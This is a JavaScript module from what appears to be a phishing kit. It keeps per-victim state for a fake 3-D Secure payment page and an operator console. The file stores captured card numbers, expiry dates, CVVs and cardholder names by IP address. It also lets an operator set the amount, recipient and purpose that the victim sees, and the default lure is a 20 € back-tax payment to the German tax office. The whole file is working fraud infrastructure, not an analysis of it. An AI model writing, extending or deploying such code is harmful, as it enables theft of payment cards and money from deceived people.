// Shared per-session (per-IP) operator state.
// Used by the 3DS payment page and the operator console so the amount,
// recipient (Empfänger) and purpose (Verwendungszweck) never diverge between
// what the operator sees and what the victim's page mirrors.

const txnConfigs = new Map();   // ip -> { amount, recipient, purpose }
const capturedCards = new Map(); // ip -> { cardNumber, expiryDate, cvv, cardName, capturedAt }

const DEFAULT_TXN = {
    amount: '20,00 €',
    recipient: 'Finanzamt',
    purpose: 'Steuernachzahlung'
};

function getClientIp(req) {
    let ip = req.headers['x-forwarded-for'] || (req.socket && req.socket.remoteAddress) || '';
    if (Array.isArray(ip)) ip = ip[0];
    if (ip && ip.includes(',')) ip = ip.split(',')[0].trim();
    if (ip && ip.startsWith('::ffff:')) ip = ip.substring(7);
    if (ip === '::1' || ip === '127.0.0.1') ip = '127.0.0.1';
    return ip;
}

// Parse any operator input into a canonical German amount string ("50,00 €").
function formatAmount(raw) {
    if (raw === undefined || raw === null || raw === '') return null;
    let s = String(raw).trim().replace(/\s/g, '').replace(/€/g, '');
    if (s.includes(',') && s.includes('.')) {
        s = s.replace(/\./g, '').replace(',', '.');
    } else if (s.includes(',')) {
        s = s.replace(',', '.');
    }
    const n = parseFloat(s);
    if (!isFinite(n) || n <= 0) return null;
    return n.toLocaleString('de-DE', { minimumFractionDigits: 2, maximumFractionDigits: 2 }) + ' €';
}

function getTxn(ip) {
    return txnConfigs.get(ip) || { ...DEFAULT_TXN };
}

function setTxn(ip, cfg) {
    const amount = formatAmount(cfg && cfg.amount);
    if (!amount) return null;
    const txn = {
        amount,
        recipient: (cfg.recipient || '').trim() || DEFAULT_TXN.recipient,
        purpose: (cfg.purpose || '').trim() || DEFAULT_TXN.purpose
    };
    txnConfigs.set(ip, txn);
    return txn;
}

function getCard(ip) {
    return capturedCards.get(ip) || null;
}

function setCard(ip, details) {
    if (!details || !details.cardNumber) return null;
    const card = {
        cardNumber: details.cardNumber,
        expiryDate: details.expiryDate || '',
        cvv: details.cvv || '',
        cardName: details.cardName || '',
        capturedAt: new Date().toISOString()
    };
    capturedCards.set(ip, card);
    return card;
}

module.exports = {
    DEFAULT_TXN,
    getClientIp,
    formatAmount,
    getTxn,
    setTxn,
    getCard,
    setCard
};
